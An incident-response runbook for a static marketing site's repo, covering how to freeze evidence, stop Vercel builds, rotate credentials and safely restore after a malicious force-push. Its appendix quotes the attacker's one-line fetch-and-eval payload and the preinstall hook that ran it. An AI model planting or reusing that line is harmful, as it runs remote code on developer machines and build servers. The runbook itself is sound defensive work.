# Incident response

Written 2026-09-10 to close residual risk 12 in [`docs/SUPPLY-CHAIN.md`](SUPPLY-CHAIN.md)
("there is no incident runbook"). That document is the *prevention and detection*
side; this is the *response* side. Read its residual-risk list before trusting
either.

> **Scope correction 2026-09-29.** This runbook was written when the repo held a static site and nothing else. `backend/` (the lead engine: accounts, personal data, the operator's OpenAI key) now exists, and a public scout is being built. For a breach of **personal data** in the backend use [`security/BREACH-RUNBOOK.md`](security/BREACH-RUNBOOK.md) (72-hour clock, IMY, register); for backend credentials the rotation list is in that file's §2 and `backend/DEPLOY.md`. Use both when a compromise touches the repo and the backend. The "no data plane" statements below are true **of the frontend and this repo's CI only**.

Written to be used by one person, alone, at 3am. Every step is a command you can
paste or a click path with the menu names in it. **A runbook is not a control:**
nothing here fires by itself, nothing here rotates a credential for you, and it
is only as good as the person following it while tired.

The worked example in the appendix is real — it happened to the sister repo
`scopes-app` on 2026-09-09 and is why the phases are in this order.

**Placeholders used throughout.** `<BAD_SHA>` — the attacker's commit, currently
on the remote. `<GOOD_SHA>` — the last commit you believe. Establish both in
Phase 0 before you type anything else.

---

## Triage — answer three questions first

They set the size of the night. Nothing below changes based on anything else.

**1. Did a build run after the bad push?**
Vercel → the phiuto project → **Deployments**. Look for a deployment whose commit
is `<BAD_SHA>`. If one exists, treat every value in that build environment as
read, and the currently served site as suspect. If none exists, you are handling
a repo compromise only, and Phase 2 shrinks to almost nothing.
The deployment row also gives you the build log — the install output is in it,
which is the best evidence of what ran.

**2. Who does the log name?**
Start at the repo's own activity feed — `https://github.com/yexin01/phiuto/activity`
— and filter for **Force push**. It records the actor plus the before and after
SHAs, and it is available on a personal repo where a full audit log is not. Then
the account log (Phase 0.4). Caveat: the actor named is the account attached to
the *credential that was used*, not proof of who held it. **Git's own author and
committer fields are unauthenticated free text** — see the appendix.

**3. Is any other repo affected?**
Same push credential, same GitHub App installation, or same laptop means the same
blast radius. `phiuto` and `scopes-app` sit on the same account and the same disk.
If the payload ran locally rather than on the builder, the answer is yes.

### What phiuto's own controls would have caught, and where

Know this before you start pulling levers — some of it already works.

| Stage | Control | Verdict on a `preinstall` payload |
|---|---|---|
| Attacker's push | local `.githooks` | **Nothing.** Hooks run on the committer's machine. Theirs, not yours |
| CI on that push | `lockscan.js` script-key allowlist (`dev, build, start, lint, typecheck`, value must be unchanged) | **Red.** Catches `preinstall` — and `postbuild`, which a `pre*`/`post*` blocklist misses |
| CI on that push | `SHA256SUMS` verified | **Red** if the guard files were edited or deleted *without* updating the manifest |
| CI's own install | `npm ci --ignore-scripts` | Payload does not execute inside CI |
| Vercel install | `installCommand` in `frontend/vercel.json` | **Only if the attacker left the file alone.** It is read from *their* commit. See Phase 1 |
| Vercel serve | shipped-bundle host diff (`verify-build-output.sh`) | Catches a literal exfil host in the bundle; not a build-time `require()` payload |

So: CI would have gone red and told you. It would not have stopped the deploy —
residual risk 1: private repo, Free plan, no required status checks, Vercel builds
on push regardless. **Detection worked; prevention was never there.** That is the
premise of this whole document.

**Work the phases in order.** The sister-repo incident is the proof: restoring
before containing invites a second push, and revoking before exporting the log
destroys your attribution.

---

## Phase 0 — Freeze and preserve evidence

Minutes. Do not skip. Evidence is destroyed by ordinary housekeeping, not by the
attacker.

**0.1 Run nothing from the tree.** No `npm install`, no `npm ci`, no `npm run`,
no `node <file>`. Do not open the repo in an editor that runs project code on
load (task-runner or format-on-open extensions count).

**0.2 Pin the refs before `git gc` can collect them.** An unreachable commit
survives only while a ref points at it, and gc runs on its own schedule.

```bash
git fetch origin --no-tags                    # updates origin/main to <BAD_SHA>
git rev-parse origin/main                     # -> <BAD_SHA>
git rev-parse 'origin/main@{1}'               # -> the pre-force SHA, if this
                                              #    clone had fetched the good state
D=$(date +%Y-%m-%d)
git update-ref "refs/incident/$D/malicious-main" <BAD_SHA>
git update-ref "refs/incident/$D/good-main"      <GOOD_SHA>
git for-each-ref refs/incident/               # confirm both are pinned
```

Then take a copy no git operation in this clone can touch:

```bash
git bundle create ~/incident-"$D"-phiuto.bundle --all
git bundle verify ~/incident-"$D"-phiuto.bundle
```

**0.3 Copy the payload out, read-only.**

```bash
mkdir -p ~/incident-"$D"/quarantine && chmod 700 ~/incident-"$D"
git show <BAD_SHA>:<path/to/payload> > ~/incident-"$D"/quarantine/payload.txt
git show --stat <BAD_SHA>            > ~/incident-"$D"/bad-commit.txt
git show <BAD_SHA>:frontend/package.json > ~/incident-"$D"/quarantine/package.json.txt
chmod 444 ~/incident-"$D"/quarantine/*
shasum -a 256 ~/incident-"$D"/quarantine/* | tee ~/incident-"$D"/quarantine/SHA256SUMS
```

The `.txt` extension is deliberate — nothing should be able to treat the file as
executable JavaScript by accident. The hash is what you hand to anyone who asks.

**0.4 Export the GitHub log BEFORE revoking anything.** Revocation deletes the
installation and token records that log entries refer to, and correlating an
entry to a credential that no longer exists is much harder.

- Personal account (this repo): GitHub → **Settings → Security log** → **Export**.
- Org-owned repo: **Organization settings → Logs → Audit log** → **Export**.

Honest limit: a personal-account security log is much thinner than an org audit
log and may not carry a git push event at all. If it does not, your attribution
evidence is the repo activity feed (triage 2), which credentials held write access
(Phase 2), and Vercel's record of which SHA it built.

**0.5 Do not curl the C2.** The payload's URL carries a campaign id. Requesting
it registers your IP against that id and confirms the payload landed. Read the
URL, write it down, pass it to whoever does takedowns. Never from your own
machine, never from the compromised network.

**0.6 Tell anyone who might install.** One line: *"Do not run `npm install` or
`npm ci` in phiuto or scopes-app until I say so."* For a solo repo that is a note
to yourself in the terminal you are about to use.

---

## Phase 1 — Contain: stop the build, not just the serving

The counter-intuitive part first, because getting it wrong means the payload keeps
executing while you believe you have stopped it.

> **Vercel's "Pause Project" stops SERVING, not BUILDING.** A push to a paused
> project still clones the repo and runs the install command on Vercel's builder,
> with that environment's variables in scope. Pausing changes what visitors get.
> It does not change whether the attacker's code executes. Do both — but only the
> first of the two below is containment.

**1.1 Stop the build trigger — suspend the Vercel GitHub App.**

- Org-owned repo: GitHub → **Organization settings → Third-party Access → GitHub
  Apps → Vercel → Suspend**.
- Personal-account repo (phiuto: `origin` is `https://github.com/yexin01/phiuto.git`):
  GitHub → **Settings → Applications → Installed GitHub Apps → Vercel → Configure**.
  Suspend it if the account offers that; if it does not, remove phiuto from
  **Repository access**, or **Uninstall**. Uninstalling breaks the project's git
  link and means re-importing the project afterwards — acceptable at 3am, but
  know it before you click.

**1.2 Stop the serving.** Vercel → project → **Settings → General → Pause
Project**. Better, if a clean deployment exists: **Deployments** → the last
known-good deployment → **Instant Rollback** / **Promote to Production**. That
serves something correct instead of nothing.

**1.3 Belt and braces from the Vercel side.** **Settings → Git → Disconnect**,
and delete every entry under **Settings → Git → Deploy Hooks**. A deploy-hook URL
is a build trigger that survives everything above and needs no GitHub App.

### Controls that look like containment and are not

- **`frontend/vercel.json`.** `installCommand: npm ci --ignore-scripts` is read
  *from the commit being built*. Whoever controls the repo controls that file —
  **a file in the repo cannot constrain whoever controls the repo.** It protects
  you from your own habits, not from an attacker with push rights.
- **The dashboard Install Command** (Settings → Build & Deployment). Vercel
  documents `vercel.json` as taking precedence over dashboard project settings,
  so the attacker's file wins over your dashboard value. Verify on your own plan
  before relying on it in either direction; do not assume it saves you.
- **Ignored Build Step** (Settings → Git → Ignored Build Step). A script that
  exits `0` to skip the build. Its ordering relative to the install step is not
  documented — do not assume it runs before dependencies are installed. Not a
  containment control.
- **Revoking your own PAT.** Stops the next push made with your credentials. The
  GitHub App has its own, which is the point of 1.1.

---

## Phase 2 — Rotate

Start with the scope, because it decides how long this phase is. For phiuto the
honest answer is short, and the shortness is the most useful thing this runbook
can tell you at 3am.

### What a compromise of the *repo and the static site* can and cannot reach

*(2026-09-29: the backend has its own data plane — client accounts, prospects' business contacts, the operator's OpenAI key. This section still describes the site and the CI, correctly; it does not describe the backend.)*

phiuto is a static two-page marketing site: no backend, no database, no auth, no
API routes, no forms, and LinkedIn is the only call to action. Verified 2026-09-10:

- `.env.example` names two variables, both commented out, both `NEXT_PUBLIC_*`:
  `NEXT_PUBLIC_SITE_URL` and `NEXT_PUBLIC_API_URL`. Neither is a credential —
  anything `NEXT_PUBLIC_` is compiled into the shipped bundle by definition.
- `grep -rn 'process\.env' frontend/src` → three lines, all in `src/lib/site.ts`,
  all deriving the public origin.
- `grep -rn 'secrets\.' .github/workflows/` → nothing. Neither workflow consumes
  a secret; both run `permissions: {}` with `persist-credentials: false`.
- README: *"No environment variables are required for the first deploy."*
- `frontend/package.json` is `"private": true` and publishes nothing, so no npm
  publish credential belongs to this repo.

**There is no phiuto data plane to rotate.** No customer data, no product tokens,
no keys, nothing this repo knows about anyone else. What is reachable is:

1. whatever else happens to be in the Vercel build environment;
2. the ability to serve arbitrary HTML on the phiuto domain — a reputation and
   phishing problem, not a data-loss one;
3. **if the payload ran on your laptop rather than the builder, everything your
   shell can read.** This is the whole risk. It is not about phiuto.

*(2026-09-29: a Python backend now exists (SQLite per workspace, OpenAI key). Its rotation list — `PHIUTO_SECRET`, `OPENAI_API_KEY`, any SearXNG/Reddit keys, TLS account key — is in `docs/security/BREACH-RUNBOOK.md` §2.)*

### The list, data-plane first

**Data plane** = anything that lets the attacker act again or reach real data.
**Service plane** = things whose loss costs you a deploy, not data. Rotate in that
order; you will run out of adrenaline before you run out of list.

| Rotate | How | Plane | Verified state on this machine, 2026-09-10 |
|---|---|---|---|
| GitHub push credential in the macOS keychain | Revoke first at Settings → **Developer settings → Personal access tokens**, then `git credential-osxkeychain erase` (feed it `host=github.com`, `protocol=https`, blank line) and re-auth on next push | **data** — push rights on every repo you own | `credential.helper=osxkeychain`, `origin` is HTTPS: this *is* the push credential |
| `gh` CLI token | `gh auth logout && gh auth login`; revoke at Settings → **Applications → Authorized OAuth Apps** | **data** | `~/.config/gh/hosts.yml` present |
| SSH keys | New keypair, delete the old public key at Settings → **SSH and GPG keys** | **data** | **Nothing to do** — `~/.ssh` is absent, no `id_*` key exists |
| npm auth token | `npm token list` / `npm token revoke <id>`; check `~/.npmrc` for an `_authToken` line | **data** | `~/.npmrc` holds exactly one line, `ignore-scripts=false`. **No auth token present** |
| Vercel account and deploy tokens | Vercel → **Account Settings → Tokens** → delete all, then create one | service | No Vercel CLI credential on disk (`~/.vercel` and `~/Library/Application Support/com.vercel.cli` both absent). Account-side tokens still exist server-side — check the dashboard |
| Vercel GitHub App installation | Suspended in Phase 1. Before re-enabling, narrow **Repository access** from "All repositories" to a named list | service — **and a suspect**, see below | Installed; it is what deploys phiuto |
| Everything else the payload could read on the same disk | Other repos' `.env.local`, browser profiles, keychain items unlocked at the time | **data** | `scopes-app` is on this disk. Treat its `.env.local` as read and rotate on that repo's own list |

### The Vercel GitHub App is itself a suspect

That installation holds org-wide read/write on **code** and **administration** —
which makes it a credential capable of performing exactly the force-push you are
responding to. "It deploys us, so it is on our side" is not evidence. Put it on
the suspect list, and narrow it from "All repositories" before re-approving it.

---

## Phase 3 — Restore

> **A force-push is the user's action, not an agent's.** `.claude/CLAUDE.md`
> constraint 2 requires an agent to ask before any `git` write, and
> `.claude/hooks/safety-guard.sh` blocks `git push --force`, `--force-with-lease`,
> `--no-verify`, `--mirror` and `+ref` refspecs outright. If you are an agent
> reading this: prepare the commands, print them, stop.
>
> Both of those files ship with the repo since ADR-0007, but the hook is inert
> until `git config core.hooksPath .githooks` is run, and never fires under a
> non-Claude agent. A fresh clone therefore has the constraint written down but
> not necessarily enforced. Do not assume you are being caught anywhere else.

`main` is the only branch in this repo (CLAUDE.md constraint 3), so there is
exactly one ref to restore. The sister-repo incident also deleted ~40 branches;
phiuto cannot lose 40 branches because it never has more than one.

**Pre-flight**

Every line below runs from the **repo root**; the subshells keep it that way.

```bash
git fetch origin --no-tags
git rev-parse origin/main                        # the lease value; expect <BAD_SHA>
git for-each-ref refs/incident/                  # evidence still pinned?
git log --oneline -3 <GOOD_SHA>
git diff --stat <GOOD_SHA> origin/main           # exactly what the attacker changed
git config core.hooksPath                        # must print .githooks
bash tools/guard/guard.sh history                # every added line, ever
git rev-parse HEAD                               # must be <GOOD_SHA> - the build
                                                 #   below proves THIS tree and
                                                 #   nothing else
( cd frontend && npm ci --ignore-scripts && npm run typecheck && npm run lint && npm run build )
```

**The restore — you type this, not an agent**

```bash
BAD=$(git rev-parse origin/main)
git push --force-with-lease=refs/heads/main:"$BAD" origin <GOOD_SHA>:refs/heads/main
```

Why that exact form: the lease says *"only accept this if the remote is still
exactly `$BAD`"*. If a **second** attacker push landed while you were rotating,
the remote tip is no longer `$BAD`, the push **aborts**, and their second commit
is still on the remote for you to look at. A plain `--force` would overwrite it
silently and you would never learn there was a second one. And
`--force-with-lease` with *no* value leases against your remote-tracking ref —
which the `git fetch` you ran five minutes ago has already updated to the
attacker's SHA. That is why the explicit `:<sha>` is the whole point.

**Post-verify**

```bash
git fetch origin --no-tags && git rev-parse origin/main    # == <GOOD_SHA>
git log --oneline -1 origin/main
git config core.hooksPath .githooks                        # re-arm; a clone is unguarded
bash tools/guard/guard.sh tracked
( cd frontend && npm ci --ignore-scripts && npm run typecheck && npm run lint && npm run build )
node tools/guard/verify-installed-tree.js frontend         # AFTER the reinstall, or you
                                                           # are proving the old tree
( cd frontend && sh ../tools/guard/verify-build-output.sh ) # AFTER the build
```

Order matters in that block too: `verify-installed-tree.js` hashes the
`node_modules` **currently on disk** against npm's cache, so running it before
the reinstall proves something about the tree you just replaced. And do not run
`npm cache verify` first — it garbage-collects the cache the check depends on.

There is no test suite — a green production build plus a clean `guard.sh` is the
gate, here as everywhere else in this repo.

Then reconnect Vercel (reverse Phase 1.1 and 1.3, with the App's repository access
narrowed), un-pause, and **confirm the deployment that goes live was built from
`<GOOD_SHA>`** — Deployments → check the commit SHA on the row, not just that it
is green. A promoted rollback serves an older build; a fresh build is what proves
the restore.

---

## Phase 4 — Harden, i.e. do not repeat

**The single control that prevents a repeat is branch protection on `main` that
blocks force-pushes and deletions.** Everything in `tools/guard/` is detection;
none of it can refuse a push.

Go and check what your plan actually offers rather than trusting this file:
GitHub → repo → **Settings → Rules → Rulesets → New branch ruleset** (older UI:
**Settings → Branches → Add branch protection rule**). Target `main`, enable
**Block force pushes** and **Restrict deletions**.

- SUPPLY-CHAIN.md residual risk 1 records this repo as **private on a Free plan
  with no required status checks**. So do not assume protection is available here:
  if the option is greyed out or a plan gate appears, that is the answer for this
  repo today, and detection is what you have. Required status checks specifically
  are the thing that plan does not give you.
- **Making the repo public unlocks the rest at no cost** — secret scanning, push
  protection, and branch protection. SUPPLY-CHAIN.md already floats this ("Worth
  weighing for a two-page marketing site with no secrets in the tree") and Phase 2
  above verified there are no secrets in the tree. It is the cheapest real fix
  available.
- Available regardless of plan, and worth doing tonight: narrow the Vercel GitHub
  App's repository access (Phase 2); keep an off-GitHub copy (`git bundle create`
  or a mirror clone) so a history rewrite is recoverable without depending on a
  reflog in one working clone.
- Close the local gap: `npm config set ignore-scripts true`, then
  `npm config get ignore-scripts` to confirm it. Checked 2026-09-10 on this
  machine, it returns **`false`** — `~/.npmrc` exists and sets the permissive
  value, so a bare `npm install` still runs lifecycle scripts as your user. See
  SUPPLY-CHAIN.md residual risk 14.

Not on this list, because it would not help: adding another check to
`tools/guard/`. The gap is not detection.

---

## Appendix — what actually happened (2026-09-09, sister repo `scopes-app`)

The worked example. Fifteen lines, because the shape is the lesson.

1. Someone force-pushed `origin/dev`, replacing 2,660 commits with **one rootless
   commit**, and deleted roughly 40 branches.
2. Against that history, the tree added exactly two things: a 99KB file
   `indexe.cjs`, and `"preinstall": "node indexe.cjs"` in `package.json`.
3. `indexe.cjs` was ~3,500 lines of plausible decoy mathematics, preceded by a
   docblock politely asserting that it *"does not open sockets"*.
4. Line 3320 was the entire payload:
   `require('https').get('https://<c2-host>/api/key?mem=<campaign-id>', r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>{eval(d)})});`
5. Fetch-and-`eval`. The malicious code is never in the repo, so no scanner in
   the repo can read it, and the operator can change it after the fact.
6. `preinstall` means this ran on **every `npm install` / `npm ci`** — every dev
   machine, every CI runner, every Vercel build — with that environment's
   variables in scope.
7. **Git author and committer are unauthenticated free text.** They were spoofed.
   Only the GitHub audit log — or, on a personal repo, the activity feed — names
   an actor, and even that names the credential, not the person.
8. The credential with the reach to do this was not a developer's: the Vercel
   GitHub App held org-wide read/write on code and administration.
9. Pausing the Vercel project was the instinctive move and the wrong one: it
   stopped serving, not building. Suspending the GitHub App stopped building.
10. Evidence was preserved by pinning the unreachable commit under
    `refs/incident/<date>/`, before gc could take the only copy.
11. The restore used `--force-with-lease=<ref>:<expected-sha>` so that a second
    attacker push would abort it rather than be silently overwritten.
12. The C2 URL was never requested from a company machine — the `mem=` parameter
    is a campaign id, and fetching it confirms a landing and logs an IP.
13. Data-plane keys were rotated before service-plane ones: the things that reach
    real data first, the things that only cost a deploy second.
14. Nothing in that repo's CI was copied into phiuto's — phiuto was already ahead
    on this exact vector (see the triage table). What phiuto lacked was this
    document.
15. Everything above cost one person one night. That is the only reason it is
    written down.

## What this runbook does not cover

- **It is not a control.** It detects nothing, blocks nothing, and rotates nothing.
  If it is out of date, it is confidently wrong — the credential table is a
  point-in-time reading of one laptop on 2026-09-10, and the click paths are
  whatever GitHub and Vercel called those menus that week. Re-verify as you go.
- **The laptop.** If the payload executed as your user, this document handles the
  repo and the deploy path. Deciding whether the machine itself is still
  trustworthy is out of scope, and the honest answer after arbitrary code
  execution is usually "no".
- **Legal, disclosure and notification for personal data.** Covered for the backend by
  `docs/security/BREACH-RUNBOOK.md` (draft: counsel to read). Nothing in *this* file is
  a notification procedure: a static marketing site with no personal data is the easy case.
- **The backend's outage and personal-data incidents.** The breach runbook covers personal
  data; a backend **outage** runbook does not exist yet (`docs/security/SLO.DRAFT.md` §3.7).
